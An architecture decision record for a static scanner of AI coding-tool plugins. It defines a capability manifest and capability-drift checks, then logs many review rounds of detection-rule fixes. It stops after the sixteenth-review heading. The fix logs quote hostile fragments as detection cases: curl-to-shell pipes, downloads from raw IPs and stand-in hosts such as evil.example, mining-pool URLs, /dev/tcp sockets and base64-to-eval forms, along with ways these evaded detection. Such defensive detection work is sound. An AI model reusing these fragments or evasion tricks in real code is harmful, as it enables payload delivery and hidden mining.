# ADR-0004: Capability manifest and capability-diff verification

Status: **Accepted**

Date: proposed 2026-12-05, accepted 2026-12-06

Decision owner: Luka Živković (founder)

The founder accepted this ADR on 2026-12-06 and chose to ship the manifest
in the v1 formats. The open questions are resolved below. Each claim below is
labeled **CURRENT** (true of the code or of an external source as observed on
2026-12-05, when the ADR was drafted), **TARGET** (what this ADR proposes), or **ASSUMPTION** (not
yet verified).

## Context

**CURRENT — what Casefile records today.** A scan produces findings (rule ID,
severity, file, line), a content hash, and a report identity. `casefile lock`
records them. `casefile verify` reports `LockDrift` (`src/lock.ts`) in these
categories:

- artifact bytes;
- policy;
- tool version;
- report version;
- report identity;
- findings added, removed, or changed.

Any change to artifact bytes is drift. An operator who reviews an update gets
two things: "the content changed" and a list of finding deltas. Each delta is
keyed by rule and location. The scanner does not answer the question the
reviewer actually has: *what can this artifact do now that it could not do
before?*

**CURRENT — the evidence already exists, but only as findings.** Since the
auto-run surface work and the threat signals (commits `1e293a2` and
`74d503b`), the scan reads what an artifact can do and emits it as separate
findings:

- hooks from every declaring location, with their event and their command or
  URL (`capability/hook-shell-command`, `capability/hook-remote-call`);
- MCP and LSP servers (`capability/mcp-server-command`,
  `capability/mcp-remote-server`, `capability/lsp-server-command`);
- settings commands and permission bypasses (`capability/settings-command`,
  `capability/settings-permission-bypass`);
- `!` shell steps and tool grants (`capability/command-shell-preprocess`,
  `capability/allowed-tools`, `capability/broad-tools`);
- package install scripts and runtime fetches together with their pin state
  (`supplychain/install-script`, `supplychain/unpinned-runtime-fetch`,
  `supplychain/runtime-package`);
- network calls, secret reads, and writes outside the artifact
  (`capability/network-call`, `capability/secret-env-read`,
  `capability/write-outside-artifact`);
- behavior signals such as persistence and privilege escalation.

There is no normalized inventory. There is also no comparison by capability: a
new hook and a reworded README look the same to `verify`, because both are
byte drift.

**CURRENT — an external comparison point.** Anthropic's official plugin
marketplace repository (`anthropics/claude-plugins-official`) contains
`.github/policy/schema.json`, observed at commit `0222014e`, dated
2026-12-04. The schema asks a model-based reviewer for a verdict on changed
external marketplace entries, with these fields:

- `may_make_external_network_calls`;
- `may_download_additional_software`;
- one `hooks` entry per hook, in the form
  `EVENT:path — gated|ungated — network:yes(host)|no`;
- `has_broad_scope_hooks`;
- `has_undisclosed_telemetry`;
- `description_matches_behavior`;
- `passes`, `summary`, and `violations`.

The same repository tracks plugin commit bumps in `.github/bump-tracking.json`.
It also has workflows that bump pinned SHAs and revert bumps that fail.

**ASSUMPTION — what the comparison suggests.** That schema reflects what a
marketplace reviewer wants to know about each update. Most of its questions
have static answers:

- network calls, and to which host;
- whether the artifact downloads software;
- which hooks exist, on which events, and how broadly they match.

Two fields need judgment about intent or disclosure:
`has_undisclosed_telemetry` and `description_matches_behavior`. The charter
excludes judging LLM output and claiming author intent (`PRODUCT.md`,
principles 1 and 6). A model-produced verdict therefore cannot be a Casefile
output.

**ASSUMPTION — where review cost sits.** For an operator, an artifact that has
already been reviewed costs most when it is updated, not when it is first
installed. Each SHA bump changes the bytes, so a byte-level lock fails, and
the operator has to re-review the whole diff by hand.

**CURRENT — charter fit.** `PRODUCT.md` lists "drift classification" as an
output that Casefile owns, and "whether current bytes, policy, findings, and
report identity match a trusted lock" as a decision Casefile makes. Classifying
drift by capability refines an existing output; it adds no new decision.

## Decision

### 1. Derive a capability manifest from static evidence (TARGET)

The scan builds a deterministic capability manifest from the same analysis
that produces findings. It adds no execution, no network access, and no model
call. Each manifest entry has these fields:

- `kind`: the type of capability (see the table below);
- `subject`: what the capability applies to;
- `attributes`: the details that matter when comparing entries;
- `evidence`: one or more `{file, line, ruleId}` pointers to the findings that
  support the entry.

An entry with no supporting finding is not allowed.

Initial kinds:

| Kind | Subject | Attributes compared |
|---|---|---|
| `hook` | event + declaring file | matcher breadth (specific / wildcard / none), action type (command / URL), network host if literal |
| `server` | MCP or LSP server name | transport, command or URL, pin state |
| `network` | literal host, or `unknown` when the host is computed | scheme (HTTPS or plain HTTP), raw IP or not |
| `runtime-fetch` | package, image, or URL | pin state (exact version, commit, digest, or unpinned) |
| `shell` | grant or step | tool-grant pattern breadth, `!` preprocessing, permission bypass |
| `secret-read` | credential store or environment pattern | — |
| `write-outside` | target path class | — |
| `persistence` / `privilege` | mechanism | — |
| `opaque-content` | file | why it was not analyzed (binary, bytecode, encrypted archive, incomplete analysis) |

Where a manifest field and an Anthropic schema field ask the same static
question, they use the same terms:

- the `network` kind covers `may_make_external_network_calls`;
- the `runtime-fetch` kind covers `may_download_additional_software`;
- the `hook` matcher breadth covers `gated|ungated` and
  `has_broad_scope_hooks`.

The manifest stays a record of static evidence, not a verdict. No field claims
that something is absent: the report says "not observed by static analysis"
and keeps `opaque-content` entries visible.

### 2. Record the manifest in the report and the lock (TARGET)

The manifest becomes a report section, included in report identity. `casefile
lock` stores it. Text output gives a short capability summary before the
findings.

### 3. Classify capability drift in `verify` (TARGET)

`verify` adds a `capabilities` drift class with three lists:

- **added:** a new kind or subject, such as a new hook, server, or host;
- **removed:** a kind or subject that no longer appears;
- **widened:** a compared attribute moved toward more access, such as a
  matcher that became a wildcard, a fetch that became unpinned, a host that
  moved from HTTPS to HTTP or to a raw IP, a broader tool grant, or a file
  that became opaque.

The order from narrower to wider access is fixed per attribute and covered by
tests.

Any byte change still fails `verify`; the exit code and gate do not change.
The capability class is extra evidence attached to that failure, available in
text and JSON. CI can then route the failure: content-only drift can go to a
fast re-lock, while widened capabilities go to a security owner.

### 4. Measure it with a development judge only (TARGET, under ADR-0001)

A development harness outside the product replays historical plugin SHA bumps
from the official marketplace's bump tracking. It checks out each old and new
commit, scans both, and measures:

- how many updates add or widen capabilities;
- whether the diff is stable across paths and repeated runs.

The harness clones repositories itself. Casefile never fetches. Results are
development regression evidence under ADR-0001 and are not public claims.

**ASSUMPTION:** the bump history and the referenced commits remain
retrievable.

### Out of charter (not proposed)

- Enforcing the manifest at runtime: sandboxing, permission prompts, hook
  interception, or MCP proxying (`PRODUCT.md`, "Decisions Casefile does not
  make").
- Fields that need a model or an intent judgment, such as undisclosed
  telemetry or whether a description matches behavior.
- Executing an artifact to observe its capabilities. That belongs to the
  separate dynamic-execution product.
- Accepting an update automatically because its capabilities did not change.
  Static analysis has false negatives, so "no capability change" is not proof
  that nothing changed.

## Open questions and their resolution

1. **Remote marketplace sources.** CURRENT: remote, command, and unrecognized
   marketplace sources are `scan/marketplace-source-*` coverage gaps that fail
   `--strict`. The capability diff matters most for exactly these
   third-party, SHA-pinned plugins. Options:
   - (a) The operator checks out each source and passes local paths (no
     change to Casefile).
   - (b) Casefile fetches sources pinned to an exact commit, as an explicit
     opt-in.

   Option (b) adds network access to the scan path, which `PRODUCT.md` does
   not address. This ADR recommends (a) and leaves (b) as its own decision.
2. **Report version.** ADR-0003 restarts formats at v1 for the launch baseline.
   Should the manifest ship inside v1, if this ADR is accepted before the
   first release, or in v2?
3. **Declared versus observed capabilities.** ASSUMPTION: Claude Code
   manifests do not currently let an author declare network or filesystem
   capabilities. If a declaration field appears, comparing declared with
   observed capabilities would be a later step and is not proposed here.
4. **Auto-accept.** Should a separate, explicit operator opt-in ever let
   `verify` pass when only bytes changed? If so, it would need at least:
   `--strict`, no new incomplete-analysis findings, an unchanged finding set,
   and an unchanged manifest. This ADR does not propose it.

**Resolution on acceptance (2026-12-06).** The founder accepted the ADR with
its recommendations and chose v1 for question 2:

1. Option (a). Casefile does not fetch marketplace sources. Remote sources
   stay coverage gaps, and the manifest lists each one as a `runtime-fetch`
   entry with its pin state.
2. The manifest ships in report v1 and lock v1. ADR-0003's pre-launch reset
   is still in force, so the first launch-baseline release carries the
   manifest in its v1 formats. Locks written before this change stop
   validating, which ADR-0003 accepts before launch.
3. Not built.
4. Not built. `verify` still fails on any byte change.

## Implementation

1. A capability module that builds the manifest from the findings and the
   surfaces model. It adds no new detection rules.
2. Report field, text summary, and JSON output, with deterministic ordering
   and path-independent subjects.
3. A lock field, and capability drift classification in `verify`.
4. Tests for each kind:
   - added, removed, widened, and narrowed cases;
   - the same artifact at two paths produces an identical manifest;
   - every manifest entry has evidence;
   - opaque content always appears in the manifest.
5. The development replay harness under `scripts/` or `benchmarks/`, outside
   the published package.

**CURRENT — implementation record (2026-12-06).**

- Checks attach structured facts to the findings they already emit
  (`src/capabilities.ts`); no detection rule changed, and the findings of
  every artifact in the development corpus and the three Anthropic
  repositories are identical to the previous build apart from the new
  `capability/agent-inherits-tools` info finding.
- Kinds follow the table above, plus `behavior` for the remaining threat
  signals (reverse shell, download-and-execute, and the like), so a new
  critical signal also shows as a capability. `persistence`, `privilege`, and
  `behavior` use the file as subject, since the signals do not yet name a
  mechanism.
- `verify` reports five lists: the three above, plus `changed` (a version,
  program, source, or command changed and nothing widened) and `narrowed`.
- Evidence may point to a suppressed finding: operator suppression hides a
  finding from the gate, not a capability from the inventory.
- Bounds: one finding contributes at most 64 subjects (the file then appears
  as `opaque-content` with reason `capability-limit`); an attribute keeps 64
  values plus a `…more` marker; text over 160 characters is cut and keeps a
  12-digit SHA-256 suffix of the whole; an entry lists at most 16 evidence
  pointers.
- The replay harness of section 4 is `scripts/capability-replay.mjs`.

**CURRENT — after the independent review (2026-12-06).** The review found
that coarse subjects could hide an update behind an entry that already
existed, so a manifest could stay unchanged while a new critical finding
appeared. The build now:

- counts the findings behind hook, behavior, persistence, and privilege
  entries (`occurrences`, which widens when it grows);
- records the `command` that runs for hooks, servers, settings commands,
  install scripts, and `!` steps (reported as changed), and a server's full
  `program`;
- names the plugin in the subject of inline hooks and servers in a
  marketplace;
- turns hosts on the line a behavior signal matched (and URL or
  `/dev/tcp` hosts on any code line of that unit), and URLs in a server's
  arguments, into `network` entries;
- reads a hook matcher as `all` when any alternative can match every name,
  and reads the matcher only from the hook group. ASSUMPTION: Claude Code
  tests the matcher as an unanchored regular expression against the tool or
  source name, as its documentation describes;
- builds the manifest with the report's sanitizer only, so evidence matches
  the findings and the manifest does not depend on the scan path;
- validates locks strictly (canonical form, known attribute names, no
  control characters, evidence inside the artifact) and sanitizes error
  messages;
- reads long matchers, tool grants, and permission rules in linear time.

A second independent review of that work reproduced eight more defects,
fixed before the commit that follows it. Casefile now:

- writes only locks that its own validation accepts: an attribute with no
  values is left out, and evidence paths are checked for `..` by `/`
  segment only (a file named `..\x.sh` is a file name on Linux). Every
  fixture and benchmark case is locked, written out, read back, and
  verified in the tests;
- validates each entry's attributes against its kind, and the length of
  every stored subject and value;
- counts two hooks whose finding messages read the same as two;
- reads a matcher as `all` when it needs no literal name character
  (`.{1}`, `x{0}`, `(?<n>.*)\k<n>`) or does not compile as a JavaScript
  regular expression, and reads it only from a hook group directly under
  the event (an action's own `hooks` list does not make it a group);
- skips, on a line whose download reads as text, only the download's facts
  and the plain network call, so a secret read there still shows;
- takes a host from a threat signal's detail only for the capture and
  tunnel signals, and reads no bare IPv4 address after `==` or on the
  other lines of a unit;
- shows C1 controls and bidi overrides as `<U+XXXX>` instead of removing
  them, so two file names cannot merge into one subject;
- reads a `tools` or `allowed-tools` key that the tolerant parser misses
  with the YAML subset reader, and reports a form it does not follow as
  `scan/manifest-unparseable` instead of as inherited tools.

The replay harness also refuses a tree whose paths collide (also when case
is ignored) or that puts an entry under a file or symlink, checks the real
path of every parent before it writes, and keeps its moved copies outside
the snapshot directory.

A third independent review reproduced five more defects, fixed in the
commit that follows it. Casefile now:

- reads mining-pool hosts and bare IPv4 addresses on every code line of a
  unit with a host-contacting signal, which the second round had dropped
  (it lost real command-and-control and pool hosts in five corpus
  artifacts); file names in a signal's detail stay out;
- reads quantifier digits and `\k<name>` references without a window, so a
  long `{000…0}` or group name cannot make a matcher read as specific;
- marks every control character in file paths and manifest text instead of
  removing it, accepts `\` and `C:` as file-name characters in the
  `/`-joined paths it writes, and validates every lock it writes before
  returning it;
- reads every tool grant with the YAML subset reader too, and prefers its
  reading where the two readers disagree;
- keeps a host written beside a download that reads as text, outside that
  text's span.

It also records the matcher text (`pattern`) and reads a matcher on an
event that ignores matchers as `all`. CURRENT: Claude Code's hooks
reference (read 2026-12-06) lists ten events without matcher support and
reads a matcher of only letters, digits, `_`, `-`, spaces, `,`, and `|` as
exact names, anything else as an unanchored JavaScript regular expression.

A fourth independent review reproduced nine more defects, fixed in the
commit that follows it. Casefile now:

- reads `\k` as a plain `k` in a matcher with no named group, and a legacy
  octal escape (`\011`) with its digits, so `\k<x|.*|>Bash` and
  `Bash|\011{0}` read as `all`;
- keeps every tool of a grant list that also holds items that are not
  names (`- [Bash]`), and still reports the list as not read;
- reads mining-pool hosts on any code line of the unit, after credentials
  (`stratum+tcp://user:pass@host`), with subdomains of a known pool, and
  written as an IPv4 address;
- does not read a version number as an address (`VERSION="2.1.0.4"`,
  `>=18.1.0.2`, `bar@1.0.0.0`), while an assigned address (`C2=…`) stays;
- marks every default-ignorable character (soft hyphens, tag characters,
  variation selectors) and writes a literal `<U+…>` as `<U+003C>U+…>`, so
  a written marker and the character it names stay apart; SARIF URIs name
  the real file, and `verify` refuses a lock whose finding text holds raw
  control characters;
- looks for a plain network call outside the text of a download that reads
  as text (the quoted string around it, or the download and its URL), and
  lets such a download hide no network call.

It also reads a null or empty tool grant (`tools:`, `tools: ~`,
`tools: null`) as absent, so an agent with one inherits every tool, not a
tool named `null`. ASSUMPTION: Claude Code reads a null grant as it reads an
omitted field. A finding message keeps one emoji presentation selector
(U+FE0F) after a visible character.

A fifth independent review reproduced nine more defects, three of them
regressions of the fourth round's fixes, fixed in the commit that follows
it. Casefile now:

- reads a YAML null from the grant's own value (on the key's line or
  below it, with comments cut) instead of matching the line, so
  `allowed-tools: Bash  # default: null` keeps its grant and `tools:`
  followed by `  null` reads as absent;
- finds a named group only outside character classes and escapes, so
  `B\k<|.*|\(?<>` reads as `all`;
- lists an address after a user (`root@…`, `x:y@…`), a flag (`-v`), or a
  tag (`>…<`), and leaves out a version after a name that ends in
  `version` (`NODE_VERSION=`, `__version__ = "`) or after `@` on a line
  that runs a JavaScript package manager, and a range (`10.0.0.0/8`); a
  download or network-call line lists its bare address too
  (`curl 203.0.113.9:8080/x`);
- reads a line's quoted strings in one pass, left to right, and blanks
  every download that reads as text on the line, not only the first;
- keeps the names in a nested list item when only the subset reader reads
  the grant, and reads an agent with lone CR line endings and no grant as
  inheriting every tool;
- lists a pool host after credentials longer than 128 characters or
  holding `@`, or written with a trailing dot, and no parent pool beside a
  pool host under it.

Two older defects it found are fixed as well: a download that read as text
no longer takes the place of a later download in the same file that runs
(that one is reported at its own severity), and the capture and tunnel host
patterns bound their labels, so a long run of `a-a-a-…` no longer costs
time quadratic in the line's length.

A sixth independent review reproduced seven regressions of those fixes,
fixed in the commit that follows it. Casefile now:

- reads a prefix length as a range only from the range's start
  (`10.0.0.0/8`), so `wget 45.9.148.21/1` keeps its host and a lock's
  capability diff shows a changed address again;
- reads a quote that never closes (`/'/`, `don't` in a comment, Ruby's
  `?'`) and a quote after a backslash as characters, so they no longer
  open a string that hides the real call after them;
- stops pool credentials at a quote, comma, query, or fragment, so a
  password or rig id written later on the line is not read as the pool;
- reads every download that reads as text on a line, with no cap, and
  blanks them in time linear in the line;
- reads a version from its context: `VER=`, `v=`, `<version>`, `--version`,
  a comparison against a name (`pkg<2.0.0.0`), and a name ending in
  `version` only in an assignment, key, or tag, so `$SERVER_VERSION
  45.9.148.21` keeps its host. A protocol prefix (`TCP:45.9.148.21`) is a
  host, an IPv6 part (`::ffff:10.1.2.3`) is not, and `@` hides a version
  only on a line that runs a JavaScript package manager as a command.

A lone-CR agent with `tools: []` now gets the same entry as with LF.

A seventh independent review reproduced six more regressions of those
fixes, fixed in the commit that follows it. Rather than tune each case,
the readings now fail wide where the text is ambiguous:

- A text span never covers another network call. The quoted string around
  a download is its span only when that string holds no other call;
  otherwise the span is the download and its arguments, up to `;`, `|`,
  `&`, `)`, or a quote. A quote read wrongly can add a host from text, but
  cannot hide a call: 2,323 random lines with a text download and a real
  call all kept the call's host.
- A stratum URL's pool is the address right after `://`, or else the first
  `@` followed by a dotted name or address and the end of the address, so
  a password may hold `,`, `#`, `?`, `@`, or a quote.
- A bare address is kept after any tag (`<host type="c2">`, `</b>`), a
  port or protocol (`TCP4:`, `8080:`), and a name that only ends in `ver`
  (`C2_SERVER = "…"`, which an intermediate version of this fix lost in
  four corpus samples before the corpus check caught it); it is left out
  after `--version "…"`, `-RequiredVersion`, the word `version`, `APP_VER=`,
  and `"npm install pkg@…"`. The per-line limit counts each address once,
  and a prefix length must end the token (`/31.sh` is a path).

An empty grant list written on the line below the key gets the same entry
with every line ending.

An eighth independent review reproduced five more fail-narrow readings,
fixed in the commit that follows it:

- A pool was lost when its port was a placeholder (`:$PORT`, `:{port}`,
  `:" + port`) or an escaped quote followed it, and replaced when a dotted
  user name or a later password held an address. Pool hosts are now read
  wide: the dotted name after `://` and after each `@` up to the next
  space or stratum URL, so a user name or password may be listed beside
  the pool, never in its place. The per-line limit counts hosts, not URLs.
- A quoted `npm` anywhere on the line hid `ssh root@<address>`. A
  `name@address` is now a version only in the package manager's own
  command, with no path or port after it.
- `$VERSION 45.9.148.21`, `C2_V=`, and `--c2-conversion` dropped a host.
  `v=` must be a whole word, the word `version` must not be a variable,
  and only flags that end in `-version` or name a required, minimum, or
  maximum version mark one.
- A text span started at an unrelated `source` identifier and covered an
  address assigned before the download. It now starts at the download's
  own `curl` or `wget`.
- A text span could cover a later `curl` or `wget` call: those now count as
  other calls, so the call and its finding are kept.

Ruby and Perl `system "…"` without parentheses, reported by the same
review as older behavior, now counts as a call that runs the download.
Over 3,667 corpus artifacts these fixes change no finding and no entry.

A ninth independent review reproduced four regressions of those fixes and
six older fail-narrow readings, fixed in the commit that follows it:

- A text span anchored at the last `curl` or `wget` of a long match could
  run past the end of its string and cover an assignment after it; and
  `Curl` or `WGET` in a name moved the anchor although the line rules
  match only lower case. A span now ends at the latest where the string
  it starts in closes, and the anchor is case-sensitive.
- The Ruby and Perl `system "…"` reading matched prose (`operating system
  '%s'`, a comment `system "out of the box"`) and made a printed install
  hint critical. It now applies only in a Ruby or Perl file (by extension
  or shebang); the tenth review below replaced the statement-start rule
  this commit added.
- Sixteen dotted user names, or nine pool URLs with dotted workers, filled
  the per-line host limit and pushed the pool out. User names, passwords,
  and malformed names no longer count, the signal's own hosts come first,
  and the limit is the per-finding subject limit plus one, so a cut shows
  as `capability-limit`. A host the signal names keeps the transport of
  its URL on the same line.
- Older readings it found: a pool written with no scheme
  (`-o pool.evil.org:3333`) was not read, nor a pool name of more than
  nine labels or with an IDN top-level domain; `::45.9.148.21:` and
  `-x45.9.148.21` were read as an IPv6 part and a version; and
  `root@45.9.148.21` on a line that also ran `npx` was read as a package
  version. A pool after a miner's `-o` or `--url` or a config's `"url":`
  is read when it has a port; names may have 16 labels and an `xn--`
  top-level domain; `::` must be followed by a hex group to start an IPv6
  part; a one-letter flag glued to an address keeps it; and `name@` is
  never read as a version, since npm versions have three parts.

Over the same 3,667 corpus artifacts these fixes change no finding and no
entry, compared with the previous commit; the repository's tests pin each
reproduced case.

A tenth independent review reproduced three fail-narrow regressions of
those fixes, fixed in the commit that follows it:

- The statement-start rule for Ruby and Perl lost `Kernel.system "…"`,
  `CORE::system "…"`, and calls in a block (`{ |u| system "…" }`), after
  `begin`, `!`, or `?`, and as a method argument, so a pipe to a shell
  there read as text. In a Ruby or Perl file, `system "…"`, `exec "…"`,
  and Ruby `spawn "…"` without parentheses now count wherever they stand,
  except in a comment or after another word inside a quoted string (the
  prose shape `"operating system '%s'"`).
- One URL per host was kept on a signal's line, so a host reached over
  both HTTPS and HTTP showed only the first transport. Every transport a
  host is reached over on the line is kept, a `/dev/tcp/` socket's
  included.
- Pool names written again in other letter case each took room before
  they were lowered, so 65 case variants of a decoy pushed the pool out
  with no `capability-limit`. Names are lowered before they count.

It also corrected two claims of the ninth section: a dotted user name such
as `w.worker` is host-shaped, so it is listed and counts toward the limit
(names that are no host shape do not), and a known pool domain read only
nine labels, so a longer name was listed cut. Known pool domains now take
up to 16 labels. Older gaps it found are fixed as well: the URL limit
counted URLs, not hosts, so 65 copies of one URL pushed another host out;
an IPv6 host in brackets (`http://[::ffff:203.0.113.9]/`) read as
`unknown`; and a pool after a glued `-opool…:3333` or a single-quoted
`'url':` was not read.

Over the same 3,667 corpus artifacts these fixes change no finding and no
entry, compared with the ninth review's parent.

An eleventh independent review reproduced two kinds of false critical and
three fail-narrow readings in that rule and in the URL reading, fixed in
the commit that follows it:

- Prose that is not inside a quoted string (a heredoc's text, POD, a
  `=begin` block, data after `__END__`) and a quoted string where `system`
  follows punctuation (`--system 'pkg'`) counted as a call, so a printed
  install hint was critical again. A `#` inside a regular expression
  (`/ #/`) was read as a comment that hid a later call on the line, and a
  call after a keyword inside an evaluated string was read as prose.
  Patching the reading case by case traded one failure for another, so
  the rule now follows where the call stands. On the download's own line
  any `system "…"`, `exec "…"`, or `spawn "…"` counts. On the lines
  around it, only one written as code counts: outside every quoted string
  and comment, and outside heredoc bodies, POD, `=begin` blocks, and data.
  A heredoc opened by a call or with backticks runs its body, and a
  heredoc line that starts with `#{…}` is no comment.
- A URL with a bracketed IPv6 host read on into a URL in its query
  (`http://[::1]:8080/fetch?u=https://evil.example/p.sh`), so the second
  host was lost; with an IPv4 or named host it was lost in every build.
  Every scheme now starts a URL of its own, also inside another URL.
- Older readings it found: a pool given as the next item of an argument
  list (`["-o", "pool…:3333"]`) was not read, and a heredoc line starting
  with `#{…}` was skipped as a comment.

A fuzz run against the threat checks then showed that a code unit kept
only the first transport of each host across its lines, the same loss the
tenth review found on one line. A host now keeps every transport its unit
reaches it over. Over the 3,667 corpus artifacts the only change is one
malware sample whose tunnel host now lists `encrypted` beside
`plaintext`; both are written in it.

A twelfth independent review showed that the text blocks of that rule hid
real calls: an `eval` or `class_eval` heredoc is code, and a `<<NAME` in a
comment, a regular expression, `class <<self`, or a multi-line string
holding `__END__` or `=head1` opened a block that made the rest of the
file text, so a call on a nearby line no longer counted. Reading every
`#` line of a heredoc body also made a commented install hint in a
written script critical. Text blocks are therefore no longer read for
calls at all. A call on a nearby line counts wherever it stands outside a
string, also after a `#` that may sit in a regular expression (`/ #/`),
unless the whole line is a comment. Heredocs are read only where that
adds a finding: a heredoc counts only when its terminator follows, a body
line is no comment only when it starts with `#{…}`, and a heredoc opened
on a line that calls `system`, `exec`, `spawn`, `popen`, or `qx` before
it runs its body (`system("bash", "-c", <<~SH)` included, which no build
read before). A call in a heredoc's text, POD, a `=begin` block, or data
after `__END__` near a download is read as a call, as it was before the
eleventh review.

Starting a URL at every scheme parsed a URL for each one, so a line of
`http:///` took a hundred times longer than before. A URL now ends where
the next scheme starts, and where it goes is kept per scheme and
authority, so a line of repeated or unparseable URLs costs about what the
slowest line did before. Over the 3,667 corpus artifacts the only change
is still the one malware sample.

A thirteenth independent review found three fail-narrow readings and one
false critical in that rule, and a cache key that differed from the URL
parser, fixed in the commit that follows it:

- Interpolation runs code in any Ruby or Perl string, a heredoc line
  included, but a `#` line was read only when it started with `#{…}` and
  stood in a heredoc that the reading had found, so `  # generated by
  #{`curl … | sh`}`, `##{…}`, Perl's `#@{[…]}` and `#${\…}` were skipped
  as comments. A `#` line that holds interpolation is now read in every
  Ruby and Perl file.
- A heredoc opened by a call was not run when it stood inside the range of
  an earlier opener that was misread (a `<<EOF` in a comment or POD,
  `class <<self`), because the reading skipped that range. Every line is
  now searched for openers, and run ranges may overlap.
- `system:` and `exec:` as a key or keyword argument (`create(system:
  <<~PROMPT)`) counted as a call, so an install hint inside a prompt was
  critical. A symbol, a key, a keyword argument, or an assignment is no
  call.
- The URL cache keyed the raw text, so a server URL holding a tab or a
  space (`https://\t/evil.example/mcp`, which the parser reads as
  `evil.example`) could be read from an entry for another URL. The key is
  now taken after the cleaning the parser does, and only for `http`,
  `https`, `ws`, `wss`, and `ftp`, whose authority the parser reads the
  same way; other schemes are parsed every time.

The reviewer's fuzzer then showed two older fail-narrow readings:

- Since the twelfth review a run heredoc counted only with a terminator
  after it, so `IO.popen(<<~SH)` or `system <<~SH` with none no longer
  ran the lines after it. A run heredoc with no terminator now runs to the
  end of the file; any other opener with none is still no heredoc.
- Since the eleventh review a call inside a string on a nearby line does
  not count, so `eval "system '#{cmd}'"` after `cmd = "curl … | sh"` was
  read as text. An `eval`, `instance_eval`, `class_eval`, or `module_eval`
  of a string, a heredoc, a `%(…)` or `qq{…}` literal, or a variable
  (`eval cmd`, `eval $code`), outside a string on a nearby line, now
  counts as a call. The tenth review's build read some of these through
  the call at the string's start, and `eval(…)` was read in every build.

Over the 3,667 corpus artifacts these fixes change nothing beyond the one
malware sample. The record of this commit also said that the reviewer's
fuzzer found no lost critical or host against the eleventh review's
build, and that the only losses against the tenth review's build were a
printed string that starts with a call (`puts "system \"x\""`); the
fourteenth review showed both too broad, as below.

A fourteenth independent review found that the commit for the thirteenth
review lost findings and read too much as a call, and found older gaps in
the same rule, fixed in the commit that follows it:

- Perl interpolation written with spaces or as another block
  (`#@{ [ … ] }`, `#${ \ … }`, `#@{ `…` }`) was still skipped as a
  comment, a loss against the eleventh review's build. A `#` line is now
  read when it holds Ruby `#{…}`, or Perl `@{…}` or `${…}` around anything
  but a plain name (`${HOME}` stays a comment), and a call in such a line
  counts near a download (`# #{system "sh", "-c", cmd}` in a heredoc).
- The thirteenth review's exclusion of symbols dropped calls made by name
  (`Kernel.send(:system, <<~SH)`, `public_send(:exec, …)`,
  `method(:system).call(…)`). A symbol is a call word again; a key or
  keyword argument (`system:`, `system =>`, `:system =>`, Perl's
  `system => <<~EOS`) and an assignment are not.
- Any `eval` before a string or a word counted, so shell setup text in a
  written or printed heredoc (`eval "$(pyenv init -)"`, `eval
  "$(brew shellenv)"`), Perl's module check (`eval "use JSON::PP; 1"`),
  Ruby blocks (`instance_eval do`), and prose (`eval the printed
  exports`) made an install hint critical. An eval now counts with
  parentheses, a heredoc, a Perl variable, a Ruby name followed only by
  punctuation or a modifier, or a string that holds interpolation, a
  variable, backticks, or a call. `instance_eval(…)`, `class_eval(…)`, and
  `module_eval(…)` with parentheses now count; no earlier build read them
  as calls, though the tenth review's build read some of their strings.
- Older gaps in reading heredocs, each confirmed to run in Ruby or Perl:
  a terminator was matched after trimming, so `SH ` or an indented `SH`
  after a plain `<<SH` ended a run heredoc early; names quoted with other
  characters (`<<~"SH-1"`, `<<"END SH"`), non-ASCII names, Perl's
  `<< "SH"` and `<<\SH`, and a heredoc opened inside interpolation
  (`` `#{<<~SH}` ``, `system "#{<<~SH}"`) were not read; an earlier opener
  on the same line, misread or past the eighth, hid a run heredoc after
  it; and `Open3.popen3` and `Open3.capture2e` did not run their heredoc.
  A terminator now stands alone on its line, indented only after `<<~`
  or `<<-`; a body is run from right after its line as well as from an
  earlier heredoc's terminator on that line; every opener on a line is
  read; and `popen3`, `capture2`, and `capture3` are call words.

Over the 3,667 corpus artifacts the only change is still the one malware
sample. A rule-and-host fuzz of Ruby and Perl files with line shapes from
both reviews, the lines meant to be quiet above left out, finds no lost
critical or host against the thirteenth or the eleventh review's build;
against the twelfth review's build the only losses are keyword arguments
such as `{ system: <<~P }`, which the thirteenth review chose to read as
text. Hostile inputs of 1 to 4 MB take time linear in their size, within
1.6 times the thirteenth review's build. The fifteenth review showed the
fuzz and timing claims too broad, as below.

A fifteenth independent review found that the commit for the fourteenth
review lost findings, read too much as a call, and was slower than it
said, fixed in the commit that follows it:

- An eval counted after a Ruby name only when punctuation or a modifier
  followed it, so `eval Base64.decode64(…)`, `eval format(…)`, Perl's
  `eval decode_base64(…)`, `eval sprintf(…)`, `eval join "", …`, and Ruby's
  `eval "sys" + "tem cmd"` were text again, a loss against the thirteenth
  review's build that hid a base64-to-exec pattern. The rule is now stated by what stays quiet: a block
  (`instance_eval do`, `instance_eval(&block)`, which had become a false
  critical), prose (a word and then another word), and a constant string
  with nothing joined to it and no code after it. Everything else counts,
  `eval @code` included. Reading a chain of names to the end of the line
  for each eval had made a line of evals take 2.6 to 3.1 times as long as
  before; nothing is chained now.
- A symbol counted as a call wherever it stood, so a prompt heredoc
  (`{ role: :system, content: <<~PROMPT }`, `prompts[:system] = <<~P`) or
  a test double (`receive(:system).with(<<~SH)`) was run. A symbol now
  counts only where it names the call (`send`, `public_send`, `__send__`,
  `method`); Perl's `$prompt{system}` is a key.
- The Perl interpolation forms were read in Ruby too, and `${…}` around
  more than a name matched shell's `${VAR:-x}`, so commented install
  hints became critical and a commented `curl` with a token read a host
  and a secret. Each language now reads only its own forms, shell
  parameter expansions are not Perl's, and Perl subscripts that run code
  (`#$x[ `…` ]`, `#$h{ … }`), a loss against the eleventh review's build,
  are read.
- A `<<NAME` after a closed `#{…}` in a string counted as in
  interpolation. Interpolation is now followed to its closing brace, and
  a heredoc or call inside it is read as code: Perl `"@{[ <<EOF ]}"`,
  Ruby `%x(#{<<~SH})` and `"ok: #{system(<<~SH)}"`, which no build read.
- Older: a heredoc that a message call takes after a call on the same
  line (`system("which uv") or abort(<<~MSG)`, Perl `… or die <<"EOF"`)
  ran, so an install hint in the message was critical when it stood more
  than three lines below the call; and an empty heredoc name (`<<""`),
  which ends at the first empty line, was not read.

Over the 3,667 corpus artifacts the only change is still the one malware
sample. A rule-and-host fuzz of Ruby and Perl files with line shapes from
the last three reviews, with the lines meant to be quiet above left out
and each language given only its own interpolation forms, finds no lost
critical or host against the fourteenth, thirteenth, or eleventh
review's build. Hostile inputs of 1 and 4 MB, the fifteenth review's line
of evals included, take time linear in their size, within about 1.4
times the thirteenth review's build. The sixteenth review showed both
claims wrong, and the message rule above undone, as below.

A sixteenth independent review found that the commit for the fifteenth
review lost findings, read too much as a call, and had a quadratic
pattern, fixed in the commit that follows it:

